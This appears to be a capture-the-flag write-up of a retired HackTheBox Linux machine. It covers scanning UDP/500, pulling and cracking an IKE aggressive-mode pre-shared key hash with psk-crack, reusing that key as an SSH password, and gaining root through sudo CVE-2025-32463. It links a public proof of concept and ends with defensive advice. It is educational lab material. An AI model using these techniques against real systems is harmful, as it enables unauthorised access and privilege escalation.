---
title: "Expressway"
date: 2026-03-07
tags: [linux, ike, vpn, psk-crack, ssh, CVE-2025-32463, sudo, privesc]
difficulty: easy
platform: HTB
description: "Linux box with IKE/ISAKMP on UDP/500: crack the PSK with psk-crack, SSH in, then exploit a vulnerable sudo version (CVE-2025-32463) to root."
summary: "An IKE pre-shared key cracks into SSH, then a vulnerable sudo gives root"
featured: false
scene: road
chain: ["IKE on UDP/500", "PSK crack", "SSH", "sudo CVE-2025-32463", "root"]
---

## Overview

| Field | Details |
|---|---|
| **Machine** | Expressway |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Status** | Retired |

## TL;DR

- Only SSH is open on TCP. UDP port 500 is the real way in: a VPN service that speaks IKE
- IKE is in aggressive mode, so it gives me a username and a hash of the shared key
- The key is in `rockyou.txt`, and the user `ike` has the same password for SSH
- `sudo` is version 1.9.17, which has a bug (CVE-2025-32463) that makes any local user root

## Tools Used

nmap, ike-scan, psk-crack, ssh

I left the cracked key and its hash out of this writeup. Every other output is what I got.

---

## Recon

I scanned with my own alias for nmap, which does TCP first and then the 100 most common UDP ports. Written out, it comes down to this:

```bash
nmap -sC -sV 10.129.211.69
nmap -sU --top-ports 100 10.129.211.69
```

```
Nmap scan report for 10.129.211.69
Host is up (0.0100s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.0p2 Debian 8 (protocol 2.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Nmap scan report for 10.129.211.69
Host is up (0.012s latency).
Not shown: 56 closed udp ports (port-unreach), 43 open|filtered udp ports (no-response)
PORT    STATE SERVICE
500/udp open  isakmp
```

TCP has nothing but SSH, and I had no username or password for it. With only a TCP scan this box would look closed. The UDP scan shows port 500, **ISAKMP**. That is the port where a VPN starts: two sides agree on the encryption and prove who they are. The protocol for that is called IKE.

---

## Enumeration

### The VPN tells me who it is

IKE version 1 can start in two ways. **Main mode** first sets up encryption and only then exchanges names. **Aggressive mode** is faster, but sends the name and a hash before there is any encryption. I used `ike-scan` with `-A` to see if this server accepts aggressive mode.

```bash
sudo ike-scan -A 10.129.211.69
```

```
Starting ike-scan 1.9.5 with 1 hosts (http://www.nta-monitor.com/tools/ike-scan/)
10.129.211.69 Aggressive Mode Handshake returned HDR=(CKY-R=a9ba19488d0dd2f6)
  SA=(Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK LifeType=Seconds LifeDuration=28800)
  KeyExchange(128 bytes) Nonce(32 bytes)
  ID(Type=ID_USER_FQDN, Value=ike@expressway.htb)
  VID=09002689dfd6b712 (XAUTH)
  VID=afcad71368a1f1c96b8696fc77570100 (Dead Peer Detection v1.0)
  Hash(20 bytes)

Ending ike-scan 1.9.5: 1 hosts scanned in 0.017 seconds (60.36 hosts/sec).
1 returned handshake; 0 returned notify
```

It does. Three things in this answer matter:

- `Auth=PSK` means that both sides use a pre-shared key, so one password that they both know
- `ike@expressway.htb` is the name of the server, and it looks like a username
- `Hash(20 bytes)` is the proof that the server knows the key

### Why this works

The server calculates that hash from the shared key and a number of values that are visible in the same conversation. So I have everything except the key. I can guess a password, do the same calculation and compare the result. That happens on my own machine, without the server noticing, and as fast as my hardware allows.

### Crack the key

With `-P`, ike-scan also prints the values that are needed for cracking. I wanted to pass along the name I had just found, so I typed this:

```bash
sudo ike-scan -A -P ike@expressway.htb 10.129.211.69
```

```
WARNING: gethostbyname failed for "ike@expressway.htb" - target ignored: Success
Starting ike-scan 1.9.5 with 1 hosts (http://www.nta-monitor.com/tools/ike-scan/)
10.129.211.69 Aggressive Mode Handshake returned HDR=(CKY-R=99a2e5a5558973ca)
  SA=(Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK LifeType=Seconds LifeDuration=28800)
  KeyExchange(128 bytes) Nonce(32 bytes)
  ID(Type=ID_USER_FQDN, Value=ike@expressway.htb)
  VID=09002689dfd6b712 (XAUTH)
  VID=afcad71368a1f1c96b8696fc77570100 (Dead Peer Detection v1.0)
  Hash(20 bytes)

IKE PSK parameters (g_xr:g_xi:cky_r:cky_i:sai_b:idir_b:ni_b:nr_b:hash_r):
<IKE_PSK_HASH_REDACTED>

Ending ike-scan 1.9.5: 1 hosts scanned in 0.017 seconds (60.52 hosts/sec).
1 returned handshake; 0 returned notify
```

The warning shows my mistake. ike-scan took the name for a second target, could not find it and skipped it. The name is not needed at all, `sudo ike-scan -A -P 10.129.211.69` does the same.

I saved the long line as `hash.txt`. I used `psk-crack`, because it comes with ike-scan and reads this format directly. Hashcat can do it too, with mode 5400 for SHA1, which is what this server uses, or 5300 for MD5.

```bash
psk-crack -d /usr/share/wordlists/rockyou.txt hash.txt
```

```
Starting psk-crack [ike-scan 1.9.5] (http://www.nta-monitor.com/tools/ike-scan/)
Running in dictionary cracking mode
key "<PASSWORD>" matches SHA1 hash <HASH>
Ending psk-crack: 8045040 iterations in 4.903 seconds (1640982.54 iterations/sec)
```

Eight million guesses in under five seconds, and the key was one of them.

---

## Foothold: the VPN key is also an SSH password

I now had the key of a VPN, a name that looks like a username and an open SSH port. A shared key should not have anything to do with a user account, but people reuse passwords, so I tried `ike` with the cracked key.

```bash
ssh ike@10.129.211.69
```

```
ike@expressway:~$ ls
user.txt
```

![user.txt as ike](/images/writeups/expressway/user.png)

That was the way in. I never had to connect to the VPN itself.

---

## Privilege Escalation: CVE-2025-32463

### An old sudo

I started with `sudo -l`, to see if `ike` may run something as root. It asked for a password, so there was no rule that works without one. Then I looked at sudo itself. It runs as root by design, so a bug in it is a direct way up.

```bash
sudo --version
```

```
Sudo version 1.9.17
Sudoers policy plugin version 1.9.17
Sudoers file grammar version 50
Sudoers I/O plugin version 1.9.17
Sudoers audit plugin version 1.9.17
```

I looked for known problems in this version and found **CVE-2025-32463**. It affects 1.9.14 up to and including 1.9.17, and there is a public proof of concept.

### Why this works

The bug is in `sudo -R`, or `--chroot`, which runs a command with another directory as the root of the file system. The vulnerable versions already switch to that directory while they are still checking whether I may run the command at all.

During that check sudo reads `/etc/nsswitch.conf`. That file tells Linux which libraries to use for looking up users. Because sudo has already switched, it reads the copy in my directory instead of the real one.

So I make a directory, put my own `nsswitch.conf` in it and let it point to a library that I control. Sudo loads that library as root, before it has decided if I am allowed to do anything. That is why this works without a single sudo rule for my user.

### Run the exploit

The proof of concept does these steps for me: it makes the directory, builds the library and calls `sudo -R`. I copied it to the machine and ran it.

```bash
nano exploit.sh
chmod +x exploit.sh
./exploit.sh
```

```
root@expressway:/# ls /root/
root.txt
```

![root shell via CVE-2025-32463](/images/writeups/expressway/root.png)

---

## Lessons Learned

The UDP scan made the difference. TCP showed one port with nothing to do on it, and the whole foothold was on the other protocol. A UDP scan is slow, but the top 100 ports are enough to catch services like IKE, SNMP and TFTP.

I also learned to read the output of a tool as a list of clues. One answer from `ike-scan` gave me the login method, the username and something to crack.

If this were a real network, I would advise the owner to:

- Switch to IKEv2, or at least turn off aggressive mode, and use certificates instead of a shared key
- If a shared key has to stay, make it long and random, so it is not in any word list
- Never use the VPN key as the password of a user account
- Update sudo to 1.9.17p1 or later, where this change was taken out again

## References

- [Sudo: advisory for CVE-2025-32463](https://www.sudo.ws/security/advisories/chroot_bug/)
- [The proof of concept I used](https://github.com/K1tt3h/CVE-2025-32463-POC)
- [RFC 2409: main mode and aggressive mode in IKE](https://www.rfc-editor.org/rfc/rfc2409)
- [ike-scan and psk-crack](https://github.com/royhills/ike-scan)
- [Hashcat: example hashes for modes 5300 and 5400](https://hashcat.net/wiki/doku.php?id=example_hashes)
